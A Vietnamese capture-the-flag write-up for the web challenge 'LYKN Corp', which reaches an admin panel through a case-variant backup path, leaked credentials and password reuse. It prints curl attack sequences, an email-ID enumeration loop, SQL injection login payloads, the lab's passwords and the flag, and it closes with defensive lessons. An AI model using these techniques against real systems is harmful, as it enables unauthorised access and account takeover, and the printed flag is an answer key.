# Writeup LYKN Corp

**Challenge:** LYKN Corp  
**Category:** Web  
**Mục tiêu:** Tìm bí mật trong hệ thống mail nội bộ/onboarding portal.  
**Flag:** `LYKNCTF{4c49268d163c41368327986a1c8a200c}`

> Ghi chú: Writeup này được viết lại theo đúng quá trình phân tích trong lab/CTF. Chỉ áp dụng các kỹ thuật này trong môi trường được phép kiểm thử.

---

## 1. Tóm tắt luồng khai thác

Chuỗi khai thác cuối cùng:

```text
/robots.txt gợi ý /backup
        ↓
Bypass chữ hoa/thường: /Backup/
        ↓
Đọc /Backup/credentials.txt
        ↓
Login tuan.nguyen : Welcome123!
        ↓
Quan sát email từ minh.le@lykn.local
        ↓
Thử password reuse: minh.le : Welcome123!
        ↓
Đọc mail thứ 2 của Minh Le
        ↓
Lấy credential admin
        ↓
Login admin và vào /admin
        ↓
Lấy flag
```

Đây là bài về **information disclosure + password reuse + credential exposure trong email nội bộ**. Các hướng như SSTI, IDOR, SQL injection, mass assignment có kiểm tra nhưng không phải hướng chính.

---

## 2. Recon ban đầu

Trang challenge mô tả một hệ thống onboarding/internal mail cho nhân viên mới.

![Challenge info](images/01_challenge_info.png)

Mở link instance thấy trang đăng nhập **LYKN Mail**.

![Login page](images/02_login_page.png)

Kiểm tra HTML cho thấy form login đơn giản:

```html
<form method="POST" action="/login">
  <input id="username" type="text" name="username">
  <input id="password" type="password" name="password">
</form>
```

![Login form HTML](images/03_login_form_html.png)

Dirsearch phát hiện vài route đáng chú ý:

```text
200 /Backup/
302 /admin -> /
302 /dashboard -> /
405 /login
200 /robots.txt
```

Điểm quan trọng: `/Backup/` viết hoa trả `200`, còn nhiều biến thể `/backup...` bị `403`.

---

## 3. robots.txt và lỗi case-sensitive path

Đọc `/robots.txt`:

```text
User-agent: *
Disallow: /backup
```

![robots.txt](images/06_robots_disallow_backup.png)

Robots không phải cơ chế bảo mật. Nó chỉ là gợi ý cho crawler không index. Với pentest/CTF, đây thường là hint để kiểm tra đường dẫn bị ẩn.

Truy cập `/Backup/` thay vì `/backup` thì thấy directory listing:

![Backup directory listing](images/07_backup_directory_listing.png)

Trong đó có file:

```text
/Backup/credentials.txt
```

Nội dung:

```text
New Employee Credentials
========================
Username: tuan.nguyen
Password: Welcome123!
```

![Credentials leak](images/04_backup_credentials.png)

Lỗi ở đây là **case-sensitive path bypass**: cấu hình/nginx hoặc logic chặn `/backup`, nhưng server thật vẫn phục vụ `/Backup/`.

---

## 4. Login tài khoản nhân viên mới

Login bằng:

```text
Username: tuan.nguyen
Password: Welcome123!
```

Sau khi login, vào inbox của Tuan có một email onboarding từ `minh.le@lykn.local`.

![Tuan onboarding email](images/05_tuan_email_onboarding.png)

Nội dung chính:

```text
Internal portal — your account has been provisioned
```

Dòng này làm mình nghi ngờ có portal/admin hoặc tài khoản nội bộ khác. Tuy nhiên email đầu tiên chưa chứa flag hoặc credential admin.

---

## 5. Kiểm tra các hướng phụ/rabbit hole

### 5.1 Flask session có role

Decode Flask session:

```bash
flask-unsign --decode --cookie '<session_cookie>'
```

Kết quả:

```python
{
  'name': 'Tuan Nguyen',
  'role': 'employee',
  'title': 'New Employee',
  'username': 'tuan.nguyen'
}
```

Vào `/admin` với session employee:

```bash
curl -b cookie.txt -i "$BASE/admin"
```

Kết quả: `403 Forbidden`.

Điều này cho thấy `/admin` check role. Ban đầu có thể nghĩ tới forge Flask session, nhưng không thể tự sửa cookie nếu chưa có `SECRET_KEY`.

---

### 5.2 IDOR `/email/<id>` không phải hướng chính

Thử đổi ID email:

```bash
for i in $(seq 1 200); do
  curl -s -b cookie.txt -o /tmp/page.html -w "%{http_code}" "$BASE/email/$i"
done
```

Kết quả chỉ có `/email/1` là hợp lệ với user Tuan, các ID khác phần lớn `404`.

![Burp email IDOR high ids](images/09_burp_email_idor_scan_high_ids.png)

![Burp email IDOR low ids](images/10_burp_email_idor_scan_low_ids.png)

`/email/0` cũng `404`.

![email 0 404](images/11_email_0_404.png)

Kết luận: không có IDOR đơn giản ở `/email/<id>` cho user Tuan.

---

### 5.3 Details/Headers không phải endpoint

Trong giao diện mail có chữ `Details` và `Headers`, nhưng kiểm tra cho thấy chúng chỉ là text/UI, không mở thêm endpoint hữu ích.

![Details Headers text](images/08_mail_details_headers_text.png)

---

### 5.4 Compose không có SSTI

Trang compose cho phép gửi mail:

![Compose form](images/12_compose_form.png)

Thử payload:

```text
{{7*7}}
```

Nếu có SSTI, kết quả sẽ thành `49`. Nhưng khi xem mail đã gửi, payload vẫn hiển thị nguyên văn:

![SSTI literal](images/13_ssti_payload_rendered_literal.png)

Kết luận: không có SSTI ở phần subject/body hiển thị mail.

---

### 5.5 Mass assignment qua `/compose/send` không thành công

Burp cho thấy endpoint gửi mail là:

```http
POST /compose/send
```

![Burp compose response](images/14_burp_compose_send_response.png)

![Burp compose history](images/15_burp_compose_send_history.png)

Thử gửi thêm field:

```bash
curl -i -s -b cookie.txt -c after_send.txt -X POST "$BASE/compose/send"   --data-urlencode "to=tuan.nguyen@lykn.local"   --data-urlencode "subject=test"   --data-urlencode "body=test"   --data-urlencode "role=admin"   --data-urlencode "title=Administrator"   --data-urlencode "name=Admin"   --data-urlencode "username=admin"
```

Decode session sau khi gửi:

```python
{
  '_flashes': [('success', 'Message sent successfully.')],
  'name': 'Tuan Nguyen',
  'role': 'employee',
  'title': 'New Employee',
  'username': 'tuan.nguyen'
}
```

Role vẫn là `employee`, vậy mass assignment không phải hướng chính.

Thư mục Sent chỉ có các email do chính mình gửi:

![Sent folder](images/16_sent_folder_two_messages.png)

---

### 5.6 SQLi login cơ bản không thành công

Test các payload auth bypass cơ bản:

```text
admin'--
admin' #
' OR '1'='1'--
' OR 1=1--
```

Server trả về:

```text
Invalid username or password.
```

Kết luận: không có SQL injection login đơn giản.

---

## 6. Pivot quan trọng: password reuse với Minh Le

Từ email đầu tiên, biết có user nội bộ:

```text
minh.le@lykn.local
```

Tài khoản Tuan dùng password mặc định:

```text
Welcome123!
```

Thử password reuse:

```bash
curl -s -i -c test_cookie.txt   -d "username=minh.le"   -d "password=Welcome123!"   "$BASE/login"
```

Login thành công. Decode session:

```python
{
  'name': 'Minh Le',
  'role': 'employee',
  'title': 'Senior Employee',
  'username': 'minh.le'
}
```

Điểm học được: khi có credential mặc định của nhân viên mới, hãy kiểm tra **password reuse** với các username đã lộ trong hệ thống, đặc biệt là người gửi mail nội bộ.

---

## 7. Đọc mail của Minh Le để lấy admin credential

Login Minh Le xong, inbox có 2 mail. Mail thứ 2 là:

```text
Re: Portal access — server maintenance tonight
```

Nội dung mail chứa credential admin:

```text
Username: admin
Password: Adm1n_S3cur3_P@ss_2026
```

![Minh mail admin credentials](images/17_minh_mail_admin_credentials.png)

Đây là lỗi **credential exposure trong email nội bộ**. Dù app có phân quyền `/admin`, nhưng admin credential lại bị chia sẻ qua email của nhân viên.

---

## 8. Login admin và lấy flag

Login bằng:

```text
Username: admin
Password: Adm1n_S3cur3_P@ss_2026
```

Vào `/admin` thành công, thấy dashboard admin và flag:

![Admin panel flag](images/18_admin_panel_flag.png)

Flag:

```text
LYKNCTF{4c49268d163c41368327986a1c8a200c}
```

---

## 9. Các lệnh khai thác chính

```bash
BASE="http://<INSTANCE>.51.79.140.18.nip.io:8080"

# 1. Đọc robots.txt
curl -s "$BASE/robots.txt"

# 2. Mở Backup và đọc credential
curl -s "$BASE/Backup/"
curl -s "$BASE/Backup/credentials.txt"

# 3. Login Tuan
rm -f tuan_cookie.txt
curl -i -c tuan_cookie.txt -s -L   -d "username=tuan.nguyen"   -d "password=Welcome123!"   "$BASE/login"

# 4. Đọc inbox/email của Tuan
curl -s -b tuan_cookie.txt "$BASE/dashboard"
curl -s -b tuan_cookie.txt "$BASE/email/1"

# 5. Password reuse: login Minh Le
rm -f minh_cookie.txt
curl -i -c minh_cookie.txt -s -L   -d "username=minh.le"   -d "password=Welcome123!"   "$BASE/login"

# 6. Đọc mail thứ 2 của Minh
curl -s -b minh_cookie.txt "$BASE/email/2"

# 7. Login admin
rm -f admin_cookie.txt
curl -i -c admin_cookie.txt -s -L   -d "username=admin"   -d "password=Adm1n_S3cur3_P@ss_2026"   "$BASE/login"

# 8. Lấy flag
curl -s -b admin_cookie.txt "$BASE/admin"
```

---

## 10. Tư duy rút ra

### 10.1 robots.txt là hint, không phải bảo mật

`Disallow: /backup` không ngăn người dùng truy cập. Nó chỉ bảo crawler không index.

### 10.2 Luôn thử biến thể chữ hoa/thường

`/backup` bị chặn nhưng `/Backup/` mở được. Đây là lỗi cấu hình rất thực tế khi rule chặn và filesystem/app xử lý path không đồng nhất.

### 10.3 Không sa đà vào rabbit hole

Ta đã kiểm tra nhiều hướng:

```text
IDOR /email/<id>
SSTI trong compose
Mass assignment qua compose/send
SQLi login
Header bypass /admin
Forge Flask cookie
```

Những hướng này có dấu hiệu đáng nghi, nhưng khi test không ra thì nên quay lại dữ kiện chắc chắn: **tài khoản, email nội bộ, người gửi, password reuse**.

### 10.4 Credential reuse rất nguy hiểm

Một password mặc định `Welcome123!` của nhân viên mới lại dùng được cho `minh.le`. Đây là bước pivot quan trọng nhất.

### 10.5 Không chia sẻ admin password qua email

Admin credential bị lộ trong email nội bộ. Trong thực tế, đây là lỗi vận hành nghiêm trọng. Nên dùng vault/password manager, rotate secret, MFA, và audit access.

---

## 11. Kết luận

Bài LYKN Corp không yêu cầu khai thác kỹ thuật phức tạp như RCE hay crack Flask secret. Bài tập trung vào tư duy pentest cơ bản nhưng rất quan trọng:

```text
Recon kỹ → đọc hint → khai thác backup leak → dùng credential → enum user nội bộ → password reuse → đọc email nhạy cảm → admin access
```

Flag cuối:

```text
LYKNCTF{4c49268d163c41368327986a1c8a200c}
```
